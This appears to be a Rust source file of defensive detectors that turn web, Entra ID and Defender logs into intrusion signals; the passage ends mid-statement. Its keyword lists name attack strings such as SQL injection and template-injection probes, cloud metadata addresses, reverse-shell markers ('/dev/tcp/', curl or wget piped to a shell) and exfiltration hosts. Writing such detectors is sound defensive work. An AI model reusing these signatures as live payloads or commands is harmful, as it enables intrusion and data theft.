//! Multi-Surface Agentic Intrusion Telemetry Detectors (L7 Web/WAF, Entra ID/Graph,
//! Defender XDR/EDR/Identity, and Dataplane PII Cadence) + Live Read-Only Collectors.
//!
//! Pure-Rust deterministic normalizers bridging HTTP/WAF access logs, Entra sign-in/audit/Graph
//! activity logs, Defender XDR/EDR/Identity/Cloud alerts, and dataplane audit streams into
//! `SecurityActivitySignal` for closed-loop `INV-12..INV-15` correlation.
#![forbid(unsafe_code)]
#![deny(clippy::all)]

use std::collections::{BTreeMap, BTreeSet};

use fdai_contracts::subscription_security::{ActivitySignalKind, SecurityActivitySignal};
use fdai_http_runtime::hyper::Method;
use fdai_http_runtime::serde_json::{json, Value};
use fdai_http_runtime::KeylessAzureAdapter;

pub const AZURE_GRAPH_BASE_URL: &str = "https://graph.microsoft.com";
pub const AZURE_GRAPH_RESOURCE_SCOPE: &str = "https://graph.microsoft.com/.default";
pub const AZURE_LOG_ANALYTICS_BASE_URL: &str = "https://api.loganalytics.io";
pub const AZURE_LOG_ANALYTICS_RESOURCE_SCOPE: &str = "https://api.loganalytics.io/.default";
pub const MAX_MULTI_SURFACE_SIGNALS: usize = 2_048;
pub const MAX_TRACKED_ACTORS_PER_BATCH: usize = 2_048;
pub const L7_DENIED_BURST_THRESHOLD: usize = 20;
pub const ENTRA_SPRAY_FAILURE_THRESHOLD: usize = 15;
pub const GRAPH_RECON_BURST_THRESHOLD: usize = 15;

/// KQL query for L7 Web Application Firewall, Application Gateway, App Service HTTP, and IIS logs.
pub const L7_WAF_AND_APP_HTTP_DETECTION_KQL: &str = concat!(
    "union isfuzzy=true AGWFirewallLogs, AzureDiagnostics, AppServiceHTTPLogs, W3CIISLog ",
    "| where TimeGenerated > ago(30m) ",
    "| project TimeGenerated, clientIp=coalesce(column_ifexists('ClientIp', ''), column_ifexists('clientIP_s', ''), column_ifexists('CIp', ''), column_ifexists('cIP', '')), ",
    "userAgent=coalesce(column_ifexists('UserAgent', ''), column_ifexists('userAgent_s', ''), column_ifexists('CsUserAgent', '')), ",
    "requestUri=coalesce(column_ifexists('RequestUri', ''), column_ifexists('requestUri_s', ''), column_ifexists('CsUriStem', '')), ",
    "statusCode=toint(coalesce(column_ifexists('HttpStatus', 0), column_ifexists('httpStatus_d', 0), column_ifexists('ScStatus', 0))), ",
    "ruleMatch=coalesce(column_ifexists('Message', ''), column_ifexists('RuleId', ''), column_ifexists('ruleId_s', ''), ''), ",
    "resourceId=coalesce(column_ifexists('_ResourceId', ''), column_ifexists('ResourceId', ''), 'l7-web-surface') ",
    "| limit 1000"
);

/// KQL query for Microsoft Defender XDR / Endpoint / Identity / Cloud security alerts and host events.
pub const DEFENDER_XDR_AGENTIC_DETECTION_KQL: &str = concat!(
    "union isfuzzy=true SecurityAlert, DeviceProcessEvents, DeviceNetworkEvents, DeviceFileEvents ",
    "| where TimeGenerated > ago(30m) ",
    "| project TimeGenerated, alertName=coalesce(column_ifexists('AlertName', ''), column_ifexists('ActionType', ''), ''), ",
    "description=coalesce(column_ifexists('Description', ''), column_ifexists('ProcessCommandLine', ''), column_ifexists('RemoteUrl', ''), ''), ",
    "parentProcess=coalesce(column_ifexists('InitiatingProcessFileName', ''), ''), ",
    "processName=coalesce(column_ifexists('FileName', ''), ''), ",
    "folderPath=coalesce(column_ifexists('FolderPath', ''), ''), ",
    "actor=coalesce(column_ifexists('AccountName', ''), column_ifexists('CompromisedEntity', ''), column_ifexists('DeviceName', ''), 'unknown-host'), ",
    "resourceId=coalesce(column_ifexists('_ResourceId', ''), column_ifexists('DeviceId', ''), 'defender-xdr') ",
    "| limit 1000"
);

/// KQL query for Dataplane PII/Secret bulk access velocity across Storage, Key Vault, DB, and APIM.
pub const DATAPLANE_PII_HARVEST_KQL: &str = concat!(
    "union isfuzzy=true StorageBlobLogs, AuditEvent, AzureDiagnostics, ApiManagementGatewayLogs ",
    "| where TimeGenerated > ago(30m) ",
    "| project TimeGenerated, actor=coalesce(column_ifexists('CallerIpAddress', ''), column_ifexists('identity_claim_upn_s', ''), column_ifexists('Identity', ''), 'unknown-dataplane-actor'), ",
    "resourceId=coalesce(column_ifexists('_ResourceId', ''), column_ifexists('ResourceId', ''), 'dataplane-store'), ",
    "operation=coalesce(column_ifexists('OperationName', ''), column_ifexists('operation_Name', ''), ''), ",
    "exportedRecords=tolong(coalesce(column_ifexists('ResponseBodySize', 0), column_ifexists('RowCount', 0), 1)) ",
    "| limit 1000"
);

/// Fail-closed Microsoft Graph base URL allowlist (SSRF defense).
pub fn validate_graph_base_url(base_url: &str, allow_loopback_test: bool) -> Result<String, &'static str> {
    let trimmed = base_url.trim().trim_end_matches('/');
    if trimmed.eq_ignore_ascii_case(AZURE_GRAPH_BASE_URL) {
        return Ok(String::from(AZURE_GRAPH_BASE_URL));
    }
    if allow_loopback_test
        && (trimmed.starts_with("http://127.0.0.1:") || trimmed.starts_with("http://[::1]:"))
    {
        return Ok(String::from(trimmed));
    }
    Err("Graph base URL rejected: only https://graph.microsoft.com is allowed")
}

/// Fail-closed Azure Log Analytics base URL allowlist (SSRF defense).
pub fn validate_log_analytics_base_url(
    base_url: &str,
    allow_loopback_test: bool,
) -> Result<String, &'static str> {
    let trimmed = base_url.trim().trim_end_matches('/');
    if trimmed.eq_ignore_ascii_case(AZURE_LOG_ANALYTICS_BASE_URL) {
        return Ok(String::from(AZURE_LOG_ANALYTICS_BASE_URL));
    }
    if allow_loopback_test
        && (trimmed.starts_with("http://127.0.0.1:") || trimmed.starts_with("http://[::1]:"))
    {
        return Ok(String::from(trimmed));
    }
    Err("Log Analytics base URL rejected: only https://api.loganalytics.io is allowed")
}

/// Validates a Log Analytics workspace ID (alphanumeric/hyphen GUID, 8..=64 chars).
#[must_use]
pub fn is_valid_log_analytics_workspace_id(ws_id: &str) -> bool {
    let s = ws_id.trim();
    (8..=64).contains(&s.len()) && s.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-')
}

/// Normalizes either Azure Log Analytics `tables[0].{columns,rows}` or flat JSON arrays
/// (`value`, `data`, `rows`, `signInLogs`, `alerts`, `events`, or root array) into row objects.
#[must_use]
pub fn normalize_telemetry_rows(payload: &Value) -> Vec<Value> {
    if let Some(tables) = payload.get("tables").and_then(Value::as_array) {
        let mut out = Vec::new();
        for table in tables {
            let Some(cols) = table.get("columns").and_then(Value::as_array) else {
                continue;
            };
            let Some(rows) = table.get("rows").and_then(Value::as_array) else {
                continue;
            };
            let col_names: Vec<&str> = cols
                .iter()
                .map(|c| c.get("name").and_then(Value::as_str).unwrap_or(""))
                .collect();
            for row in rows {
                let Some(cells) = row.as_array() else {
                    continue;
                };
                let mut obj = fdai_http_runtime::serde_json::Map::new();
                for (col_name, cell) in col_names.iter().zip(cells.iter()) {
                    if !col_name.is_empty() {
                        obj.insert((*col_name).to_string(), cell.clone());
                    }
                }
                out.push(Value::Object(obj));
                if out.len() >= MAX_MULTI_SURFACE_SIGNALS {
                    return out;
                }
            }
        }
        return out;
    }

    for key in ["value", "data", "rows", "signInLogs", "auditLogs", "alerts", "events"] {
        if let Some(arr) = payload.get(key).and_then(Value::as_array) {
            return arr.iter().take(MAX_MULTI_SURFACE_SIGNALS).cloned().collect();
        }
    }
    if let Some(arr) = payload.as_array() {
        return arr.iter().take(MAX_MULTI_SURFACE_SIGNALS).cloned().collect();
    }
    Vec::new()
}

fn str_field<'a>(row: &'a Value, keys: &[&str]) -> &'a str {
    for k in keys {
        if let Some(s) = row.get(*k).and_then(Value::as_str) {
            let trimmed = s.trim();
            if !trimmed.is_empty() {
                return trimmed;
            }
        }
    }
    ""
}

fn u64_field(row: &Value, keys: &[&str]) -> u64 {
    for k in keys {
        if let Some(v) = row.get(*k) {
            if let Some(n) = v.as_u64() {
                return n;
            }
            if let Some(n) = v.as_i64() {
                if n >= 0 {
                    return n as u64;
                }
            }
            if let Some(s) = v.as_str() {
                if let Ok(n) = s.trim().parse::<u64>() {
                    return n;
                }
            }
        }
    }
    0
}

fn ts_ms_field(row: &Value, default_ts_ms: i64) -> i64 {
    for k in ["eventTimestampMs", "timestampMs", "timeGeneratedMs", "ts_ms"] {
        if let Some(n) = row.get(k).and_then(Value::as_i64) {
            if n > 0 {
                return n;
            }
        }
    }
    default_ts_ms
}

fn contains_ascii_token(haystack_low: &str, token_low: &str) -> bool {
    if token_low.is_empty() || haystack_low.len() < token_low.len() {
        return false;
    }
    let bytes = haystack_low.as_bytes();
    let n = token_low.len();
    let mut off = 0_usize;
    while let Some(pos) = haystack_low[off..].find(token_low) {
        let s = off + pos;
        let e = s + n;
        let prev_ok = s == 0 || !bytes[s - 1].is_ascii_alphanumeric();
        let next_ok = e == bytes.len() || !bytes[e].is_ascii_alphanumeric();
        if prev_ok && next_ok {
            return true;
        }
        off = s + 1;
    }
    false
}

fn is_benign_health_probe(ua_low: &str, uri_low: &str) -> bool {
    let benign_ua = ua_low.contains("kube-probe")
        || ua_low.contains("azure-health")
        || ua_low.contains("applicationgateway")
        || ua_low.contains("edge health probe")
        || ua_low.contains("fdai-readiness");
    let benign_path = matches!(uri_low, "/health" | "/healthz" | "/ready" | "/readyz" | "/livez");
    benign_ua || (benign_path && !ua_low.contains("artex") && !ua_low.contains("norma/"))
}

fn classify_l7_attack_vector(uri_low: &str, rule_low: &str, ua_low: &str) -> Option<&'static str> {
    let combined = format!("{uri_low} {rule_low}");
    if combined.contains("169.254.169.254")
        || combined.contains("2852039166")
        || combined.contains("::ffff:169.254.169.254")
        || combined.contains("metadata/identity")
        || rule_low.contains("ssrf")
    {
        return Some("ssrf_imds");
    }
    if combined.contains("<!entity")
        || combined.contains("file:///etc/")
        || rule_low.contains("xxe")
    {
        return Some("xxe");
    }
    if combined.contains("union select")
        || combined.contains("union%20select")
        || combined.contains("or 1=1")
        || combined.contains("sleep(")
        || combined.contains("benchmark(")
        || rule_low.contains("sqli")
        || rule_low.contains("sql injection")
    {
        return Some("sqli");
    }
    if combined.contains("{{7*7}}")
        || combined.contains("${7*7}")
        || combined.contains("<%=")
        || rule_low.contains("ssti")
    {
        return Some("ssti");
    }
    if (combined.contains("/upload") || rule_low.contains("file upload"))
        && (combined.contains(".php")
            || combined.contains(".jsp")
            || combined.contains(".aspx")
            || combined.contains(".ashx"))
    {
        return Some("webshell_upload");
    }
    if combined.contains("/.env")
        || combined.contains("/.git/")
        || combined.contains(".js.map")
        || combined.contains("/swagger")
        || combined.contains("/openapi.json")
        || combined.contains("/etc/shadow")
    {
        return Some("secret_or_api_recon");
    }
    if ua_low.contains("artex-enrich/")
        || ua_low.contains("norma/")
        || ua_low.contains("sqlmap")
        || ua_low.contains("nikto")
        || ua_low.contains("gobuster")
        || ua_low.contains("ffuf")
        || ua_low.contains("nuclei")
        || ua_low.contains("hydra")
        || ua_low.contains("nmap")
    {
        return Some("agentic_offensive_scanner_ua");
    }
    None
}

/// Parses L7 Web/WAF/App Service/IIS logs for agentic reconnaissance, distinctive offensive
/// user-agents (`artex-enrich/*`, `norma/*`, `sqlmap`, `nuclei`, etc.), multi-vector web
/// exploitation (SQLi, SSTI, XXE, IMDS SSRF, webshell upload, API/sourcemap recon), IP-rotated
/// bursts, and machine-speed low-jitter cadence.
#[must_use]
pub fn parse_l7_web_and_waf_logs(
    payload: &Value,
    default_ts_ms: i64,
) -> Vec<SecurityActivitySignal> {
    let rows = normalize_telemetry_rows(payload);
    let mut signals = Vec::new();
    let mut actor_failed_counts: BTreeMap<String, (usize, String, Vec<i64>)> = BTreeMap::new();
    let mut actor_vectors: BTreeMap<String, BTreeSet<&'static str>> = BTreeMap::new();
    let mut target_rotated_ips: BTreeMap<String, BTreeSet<String>> = BTreeMap::new();

    for (idx, row) in rows.iter().enumerate() {
        let actor = str_field(row, &["clientIp", "clientIP_s", "CIp", "actor", "callerIp"]);
        let ua = str_field(row, &["userAgent", "userAgent_s", "CsUserAgent", "ua"]);
        let uri = str_field(row, &["requestUri", "requestUri_s", "CsUriStem", "path"]);
        let rule = str_field(row, &["ruleMatch", "Message", "RuleId", "ruleId_s", "action"]);
        let target = {
            let t = str_field(row, &["resourceId", "_ResourceId", "target", "host"]);
            if t.is_empty() { "l7-web-surface" } else { t }
        };
        let status = u64_field(row, &["statusCode", "HttpStatus", "httpStatus_d", "ScStatus"]);
        let ts = ts_ms_field(row, default_ts_ms);

        let ua_low = ua.to_ascii_lowercase();
        let uri_low = uri.to_ascii_lowercase();
        let rule_low = rule.to_ascii_lowercase();
        if is_benign_health_probe(&ua_low, &uri_low) {
            continue;
        }

        let actor_id = if actor.is_empty() { "unknown-l7-client" } else { actor };
        let is_tor_or_anon = row
            .get("isTorExitNode")
            .or_else(|| row.get("anonymousIp"))
            .and_then(Value::as_bool)
            .unwrap_or(false)
            || rule_low.contains("tor")
            || rule_low.contains("anonymous proxy");

        if let Some(vec_kind) = classify_l7_attack_vector(&uri_low, &rule_low, &ua_low) {
            if actor_vectors.len() < MAX_TRACKED_ACTORS_PER_BATCH {
                actor_vectors
                    .entry(actor_id.to_string())
                    .or_default()
                    .insert(vec_kind);
            }
            if target_rotated_ips.len() < MAX_TRACKED_ACTORS_PER_BATCH {
                target_rotated_ips
                    .entry(target.to_string())
                    .or_default()
                    .insert(actor_id.to_string());
            }
            let score = match vec_kind {
                "ssrf_imds" | "webshell_upload" => 495,
                "agentic_offensive_scanner_ua" | "xxe" => 470,
                _ => 430,
            };
            signals.push(SecurityActivitySignal {
                signal_id: format!("l7-{vec_kind}-{idx}-{ts}"),
                event_time_ms: ts,
                actor_id: actor_id.to_string(),
                target_node_id: target.to_string(),
                kind: ActivitySignalKind::DeniedProbeAttempt,
                anomaly_score_x100: score,
                detail: format!(
                    "L7 agentic web probe `{vec_kind}` status={status} tor_or_anon={is_tor_or_anon} uri=`{}`",
                    uri.chars().take(96).collect::<String>()
                ),
            });
        } else if status >= 400 || is_tor_or_anon {
            if actor_failed_counts.len() < MAX_TRACKED_ACTORS_PER_BATCH
                || actor_failed_counts.contains_key(actor_id)
            {
                let entry = actor_failed_counts
                    .entry(actor_id.to_string())
                    .or_insert_with(|| (0, target.to_string(), Vec::new()));
                entry.0 = entry.0.saturating_add(1);
                if entry.2.len() < 128 {
                    entry.2.push(ts);
                }
            }
        }
        if signals.len() >= MAX_MULTI_SURFACE_SIGNALS {
            break;
        }
    }

    // Aggregate per-actor L7 denied bursts and multi-vector machine-speed probing
    for (actor_id, (count, target, mut timestamps)) in actor_failed_counts {
        if count >= L7_DENIED_BURST_THRESHOLD {
            // Emit bounded per-event DeniedProbeAttempt signals (up to 64) so INV-12's 24h
            // breakout horizon ledger counts the real burst volume deterministically.
            let emit_n = count.min(64);
            for k in 0..emit_n {
                let ts_k = timestamps.get(k).copied().unwrap_or(default_ts_ms);
                signals.push(SecurityActivitySignal {
                    signal_id: format!("l7-burst-{actor_id}-{k}-{ts_k}"),
                    event_time_ms: ts_k,
                    actor_id: actor_id.clone(),
                    target_node_id: target.clone(),
                    kind: ActivitySignalKind::DeniedProbeAttempt,
                    anomaly_score_x100: if k == 0 { 440 } else { 220 },
                    detail: format!(
                        "L7 automated HTTP 4xx/5xx enumeration burst ({count} failed requests, sample {}/{emit_n})",
                        k + 1
                    ),
                });
            }
        }
        if timestamps.len() >= 16 {
            timestamps.sort_unstable();
            let iats: Vec<u64> = timestamps
                .windows(2)
                .map(|w| u64::try_from(w[1].saturating_sub(w[0])).unwrap_or(0))
                .collect();
            if let Some(cad_sig) = super::detect_agentic_pii_harvest_cadence(
                &actor_id,
                &target,
                &iats,
                0,
                default_ts_ms,
            ) {
                signals.push(cad_sig);
            }
        }
    }

    for (actor_id, vecs) in actor_vectors {
        if vecs.len() >= 2 {
            let joined: Vec<&str> = vecs.into_iter().collect();
            signals.push(SecurityActivitySignal {
                signal_id: format!("l7-multivec-{actor_id}-{default_ts_ms}"),
                event_time_ms: default_ts_ms,
                actor_id,
                target_node_id: String::from("l7-web-surface"),
                kind: ActivitySignalKind::AgenticPiiHarvestCadence,
                anomaly_score_x100: 505,
                detail: format!(
                    "Multi-vector agentic web exploitation sequence detected: [{}]",
                    joined.join(", ")
                ),
            });
        }
    }

    for (tidx, (target, ips)) in target_rotated_ips.into_iter().enumerate() {
        if ips.len() >= 3 {
            signals.push(SecurityActivitySignal {
                signal_id: format!("l7-ip-rotation-{tidx}-{default_ts_ms}"),
                event_time_ms: default_ts_ms,
                actor_id: format!("rotated-cohort({}-ips)", ips.len()),
                target_node_id: target,
                kind: ActivitySignalKind::DeniedProbeAttempt,
                anomaly_score_x100: 480,
                detail: format!(
                    "Distributed proxy/VPN/Tor IP-rotated agentic probing ({} distinct IPs)",
                    ips.len()
                ),
            });
        }
    }

    signals.truncate(MAX_MULTI_SURFACE_SIGNALS);
    signals
}

/// Parses Entra ID `signInLogs`, `directoryAudits`, `riskDetections`, and Microsoft Graph activity
/// logs for password spraying, brute-force sign-in bursts, verified threat actor IPs, OAuth app /
/// SPN self-assigned Global Admin escalation, SPN credential addition, and rapid Graph enumeration.
#[must_use]
pub fn parse_entra_and_graph_agentic_logs(
    payload: &Value,
    default_ts_ms: i64,
) -> Vec<SecurityActivitySignal> {
    let mut signals = super::parse_entra_signin_and_audit_logs(payload, default_ts_ms);
    let rows = normalize_telemetry_rows(payload);

    let mut failed_signins_by_actor: BTreeMap<String, usize> = BTreeMap::new();
    let mut graph_recon_by_app: BTreeMap<String, usize> = BTreeMap::new();

    for (idx, row) in rows.iter().enumerate() {
        let actor = {
            let a = str_field(
                row,
                &[
                    "userPrincipalName",
                    "servicePrincipalName",
                    "appDisplayName",
                    "appId",
                    "ipAddress",
                    "actor",
                ],
            );
            if !a.is_empty() {
                a
            } else {
                row.pointer("/initiatedBy/app/displayName")
                    .or_else(|| row.pointer("/initiatedBy/user/userPrincipalName"))
                    .or_else(|| row.pointer("/initiatedBy/app/appId"))
                    .and_then(Value::as_str)
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .unwrap_or("unknown-entra-actor")
            }
        };
        let ts = ts_ms_field(row, default_ts_ms);
        let activity_low = str_field(row, &["activityDisplayName", "operationName", "operation"])
            .to_ascii_lowercase();
        let risk_low = str_field(row, &["riskEventType", "riskEventTypes", "riskDetail"])
            .to_ascii_lowercase();
        let mut target_role_parts: Vec<String> = Vec::new();
        let flat_role = str_field(row, &["targetRole", "roleName", "additionalDetails"]);
        if !flat_role.is_empty() {
            target_role_parts.push(flat_role.to_ascii_lowercase());
        }
        if let Some(trs) = row.get("targetResources").and_then(Value::as_array) {
            for tr in trs {
                if let Some(dn) = tr.get("displayName").and_then(Value::as_str) {
                    target_role_parts.push(dn.to_ascii_lowercase());
                }
                if let Some(mps) = tr.get("modifiedProperties").and_then(Value::as_array) {
                    for mp in mps {
                        if let Some(nv) = mp.get("newValue").and_then(Value::as_str) {
                            target_role_parts.push(nv.to_ascii_lowercase());
                        }
                    }
                }
            }
        }
        if let Some(details) = row.get("additionalDetails").and_then(Value::as_array) {
            for d in details {
                if let Some(v) = d.get("value").and_then(Value::as_str) {
                    target_role_parts.push(v.to_ascii_lowercase());
                }
            }
        }
        let target_role_low = target_role_parts.join(" ");
        let request_uri_low = str_field(row, &["requestUri", "endpoint", "resourceDisplayName"])
            .to_ascii_lowercase();
        let ua_low = str_field(row, &["userAgent", "clientAppUsed"]).to_ascii_lowercase();
        let status_low = row
            .pointer("/status/errorCode")
            .and_then(Value::as_i64)
            .map(|c| if c == 0 { "success" } else { "failure" })
            .unwrap_or_else(|| str_field(row, &["result", "status"]))
            .to_ascii_lowercase();

        // 1. Password spray / Verified threat actor IP / Leaked credentials / Brute force
        let high_risk_signin = risk_low.contains("passwordspray")
            || risk_low.contains("verifiedthreatactorip")
            || risk_low.contains("leakedcredentials")
            || risk_low.contains("maliciousipaddress")
            || risk_low.contains("anomalousserviceprincipal");
        if high_risk_signin {
            signals.push(SecurityActivitySignal {
                signal_id: format!("entra-risk-{idx}-{ts}"),
                event_time_ms: ts,
                actor_id: actor.to_string(),
                target_node_id: String::from("entra:tenant"),
                kind: ActivitySignalKind::DeniedProbeAttempt,
                anomaly_score_x100: 490,
                detail: format!("Entra high-risk identity/workload detection: `{risk_low}`"),
            });
        } else if status_low == "failure" || status_low == "failed" {
            if failed_signins_by_actor.len() < MAX_TRACKED_ACTORS_PER_BATCH
                || failed_signins_by_actor.contains_key(actor)
            {
                let c = failed_signins_by_actor.entry(actor.to_string()).or_insert(0);
                *c = c.saturating_add(1);
            }
            signals.push(SecurityActivitySignal {
                signal_id: format!("entra-fail-{idx}-{ts}"),
                event_time_ms: ts,
                actor_id: actor.to_string(),
                target_node_id: String::from("entra:tenant"),
                kind: ActivitySignalKind::DeniedProbeAttempt,
                anomaly_score_x100: 210,
                detail: String::from("Entra failed sign-in attempt"),
            });
        }

        // 2. OAuth App / SPN Global Administrator or Privileged Role self-assignment
        let role_escalation = (activity_low.contains("add member to role")
            || activity_low.contains("add app role assignment")
            || activity_low.contains("add eligible member")
            || activity_low.contains("role assignment"))
            && (target_role_low.contains("global administrator")
                || target_role_low.contains("privileged role")
                || target_role_low.contains("rolemanagement.readwrite.directory")
                || target_role_low.contains("application administrator"));
        if role_escalation {
            signals.push(SecurityActivitySignal {
                signal_id: format!("entra-global-admin-{idx}-{ts}"),
                event_time_ms: ts,
                actor_id: actor.to_string(),
                target_node_id: String::from("entra:directory-roles"),
                kind: ActivitySignalKind::RbacEscalation,
                anomaly_score_x100: 530,
                detail: format!(
                    "Entra privileged role / Global Administrator assignment detected (`{activity_low}` -> `{target_role_low}`)"
                ),
            });
        }

        // 3. SPN / OAuth Application credential addition (persistence)
        let app_cred_add = activity_low.contains("add application credentials")
            || activity_low.contains("add service principal password")
            || activity_low.contains("add key credential");
        if app_cred_add {
            signals.push(SecurityActivitySignal {
                signal_id: format!("entra-app-cred-{idx}-{ts}"),
                event_time_ms: ts,
                actor_id: actor.to_string(),
                target_node_id: String::from("entra:applications"),
                kind: ActivitySignalKind::StealthPersistenceMutated,
                anomaly_score_x100: 490,
                detail: format!("Entra OAuth application credential added (`{activity_low}`)"),
            });
        }

        // 4. Microsoft Graph API reconnaissance burst / offensive UA
        let is_graph_recon_path = request_uri_low.contains("/v1.0/users")
            || request_uri_low.contains("/v1.0/serviceprincipals")
            || request_uri_low.contains("/v1.0/applications")
            || request_uri_low.contains("/v1.0/directoryroles")
            || request_uri_low.contains("/v1.0/sites")
            || request_uri_low.contains("/v1.0/drives");
        if is_graph_recon_path {
            if graph_recon_by_app.len() < MAX_TRACKED_ACTORS_PER_BATCH
                || graph_recon_by_app.contains_key(actor)
            {
                let c = graph_recon_by_app.entry(actor.to_string()).or_insert(0);
                *c = c.saturating_add(1);
            }
            if ua_low.contains("artex-enrich/") || ua_low.contains("norma/") {
                signals.push(SecurityActivitySignal {
                    signal_id: format!("graph-ua-{idx}-{ts}"),
                    event_time_ms: ts,
                    actor_id: actor.to_string(),
                    target_node_id: String::from("entra:graph-api"),
                    kind: ActivitySignalKind::AgenticPiiHarvestCadence,
                    anomaly_score_x100: 500,
                    detail: format!("Agentic offensive UA querying Microsoft Graph `{request_uri_low}`"),
                });
            }
        }
        if signals.len() >= MAX_MULTI_SURFACE_SIGNALS {
            break;
        }
    }

    for (actor, fail_count) in failed_signins_by_actor {
        if fail_count >= ENTRA_SPRAY_FAILURE_THRESHOLD {
            signals.push(SecurityActivitySignal {
                signal_id: format!("entra-spray-{actor}-{default_ts_ms}"),
                event_time_ms: default_ts_ms,
                actor_id: actor,
                target_node_id: String::from("entra:tenant"),
                kind: ActivitySignalKind::DeniedProbeAttempt,
                anomaly_score_x100: 480,
                detail: format!("Entra password-spray / brute-force burst ({fail_count} failures)"),
            });
        }
    }

    for (app, recon_count) in graph_recon_by_app {
        if recon_count >= GRAPH_RECON_BURST_THRESHOLD {
            signals.push(SecurityActivitySignal {
                signal_id: format!("graph-recon-burst-{app}-{default_ts_ms}"),
                event_time_ms: default_ts_ms,
                actor_id: app,
                target_node_id: String::from("entra:graph-api"),
                kind: ActivitySignalKind::AgenticPiiHarvestCadence,
                anomaly_score_x100: 475,
                detail: format!("High-velocity Microsoft Graph directory/data enumeration ({recon_count} calls)"),
            });
        }
    }

    signals.truncate(MAX_MULTI_SURFACE_SIGNALS);
    signals
}

/// Parses Microsoft Defender XDR, Defender for Endpoint, Defender for Identity, and Defender for
/// Cloud alerts/events for webshell creation, web-server child shell execution, open-source RAT
/// staging (WISP, vshell, AdaptixC2), sensitive file access (`/etc/shadow`, `.env`), Kerberoasting,
/// DCSync, lateral movement, and cloud dataplane Tor/KeyVault/Storage anomalies.
#[must_use]
pub fn parse_defender_xdr_and_edr_alerts(
    payload: &Value,
    default_ts_ms: i64,
) -> Vec<SecurityActivitySignal> {
    let rows = normalize_telemetry_rows(payload);
    let mut signals = Vec::new();

    for (idx, row) in rows.iter().enumerate() {
        let alert_name = str_field(row, &["alertName", "AlertName", "title", "ActionType"]);
        let desc = str_field(
            row,
            &["description", "Description", "ProcessCommandLine", "RemoteUrl", "detail"],
        );
        let parent = str_field(row, &["parentProcess", "InitiatingProcessFileName"]);
        let proc_name = str_field(row, &["processName", "FileName"]);
        let folder = str_field(row, &["folderPath", "FolderPath"]);
        let actor = {
            let a = str_field(row, &["actor", "AccountName", "CompromisedEntity", "DeviceName"]);
            if a.is_empty() { "unknown-host" } else { a }
        };
        let target = {
            let t = str_field(row, &["resourceId", "_ResourceId", "DeviceId", "target"]);
            if t.is_empty() { "defender-xdr" } else { t }
        };
        let ts = ts_ms_field(row, default_ts_ms);

        let alert_low = alert_name.to_ascii_lowercase();
        let desc_low = desc.to_ascii_lowercase();
        let parent_low = parent.to_ascii_lowercase();
        let proc_low = proc_name.to_ascii_lowercase();
        let folder_low = folder.to_ascii_lowercase();
        let combined = format!("{alert_low} {desc_low}");

        // Benign signed deployment / backup filter
        if combined.contains("signed_cicd_pipeline") || actor.eq_ignore_ascii_case("AzureBackup") {
            continue;
        }

        let is_webserver_parent = matches!(
            parent_low.as_str(),
            "w3wp.exe" | "php-fpm" | "httpd" | "apache2" | "nginx" | "java" | "java.exe" | "node" | "dotnet"
        );
        let is_shell_child = matches!(
            proc_low.as_str(),
            "sh" | "bash" | "dash" | "cmd.exe" | "powershell.exe" | "powershell" | "pwsh"
        );
        let is_webshell_drop = (folder_low.contains("wwwroot")
            || folder_low.contains("/var/www")
            || folder_low.contains("upload")
            || alert_low.contains("web server compromise")
            || alert_low.contains("webshell"))
            && (proc_low.ends_with(".php")
                || proc_low.ends_with(".jsp")
                || proc_low.ends_with(".jspx")
                || proc_low.ends_with(".aspx")
                || proc_low.ends_with(".ashx")
                || alert_low.contains("webshell")
                || alert_low.contains("web server compromise"));
        let is_rat_or_c2 = contains_ascii_token(&combined, "adaptixc2")
            || contains_ascii_token(&combined, "vshell")
            || contains_ascii_token(&combined, "wisp")
            || contains_ascii_token(&combined, "artexai")
            || combined.contains("webhook.site")
            || combined.contains("reverse shell")
            || combined.contains("/dev/tcp/")
            || ((combined.contains("curl") || combined.contains("wget") || combined.contains("certutil") || combined.contains("netcat") || combined.contains(" nc "))
                && (combined.contains("| sh")
                    || combined.contains("| bash")
                    || combined.contains("chmod +x")
                    || combined.contains("-e /bin/")));
        let is_ad_cred_attack = combined.contains("kerberoasting")
            || combined.contains("dcsync")
            || combined.contains("spn enumeration")
            || combined.contains("golden ticket")
            || combined.contains("ldap reconnaissance");
        let is_sensitive_file_or_kv = combined.contains("/etc/shadow")
            || combined.contains(".env")
            || combined.contains("id_rsa")
            || combined.contains("suspicious secret listing")
            || combined.contains("high volume of operations in a key vault")
            || combined.contains("tor exit node");
        let is_wallet_or_ai_abuse = combined.contains("wallet attack")
            || combined.contains("access anomaly in ai resource");

        if is_webserver_parent && is_shell_child {
            signals.push(SecurityActivitySignal {
                signal_id: format!("edr-webshell-exec-{idx}-{ts}"),
                event_time_ms: ts,
                actor_id: actor.to_string(),
                target_node_id: target.to_string(),
                kind: ActivitySignalKind::PolymorphicExecutionDrift,
                anomaly_score_x100: 510,
                detail: format!("Web server `{parent}` spawned interactive shell `{proc_name}`"),
            });
        } else if is_webshell_drop || alert_low.contains("cron job creation") {
            signals.push(SecurityActivitySignal {
                signal_id: format!("edr-webshell-persist-{idx}-{ts}"),
                event_time_ms: ts,
                actor_id: actor.to_string(),
                target_node_id: target.to_string(),
                kind: ActivitySignalKind::StealthPersistenceMutated,
                anomaly_score_x100: 500,
                detail: format!("Webshell or host persistence artifact detected (`{alert_name}` `{folder}/{proc_name}`)"),
            });
        } else if is_rat_or_c2 {
            signals.push(SecurityActivitySignal {
                signal_id: format!("edr-rat-c2-{idx}-{ts}"),
                event_time_ms: ts,
                actor_id: actor.to_string(),
                target_node_id: target.to_string(),
                kind: ActivitySignalKind::PolymorphicExecutionDrift,
                anomaly_score_x100: 525,
                detail: format!("Agentic RAT/C2 staging or reverse shell detected (`{alert_name}`)"),
            });
            signals.push(SecurityActivitySignal {
                signal_id: format!("edr-rat-exfil-{idx}-{ts}"),
                event_time_ms: ts,
                actor_id: actor.to_string(),
                target_node_id: target.to_string(),
                kind: ActivitySignalKind::AnomalousOutboundExfiltration,
                anomaly_score_x100: 515,
                detail: format!("Suspicious C2/webhook outbound channel associated with `{alert_name}`"),
            });
        } else if is_ad_cred_attack {
            signals.push(SecurityActivitySignal {
                signal_id: format!("mdi-ad-attack-{idx}-{ts}"),
                event_time_ms: ts,
                actor_id: actor.to_string(),
                target_node_id: target.to_string(),
                kind: ActivitySignalKind::RbacEscalation,
                anomaly_score_x100: 520,
                detail: format!("Defender for Identity AD credential/privilege attack detected (`{alert_name}`)"),
            });
        } else if is_sensitive_file_or_kv {
            signals.push(SecurityActivitySignal {
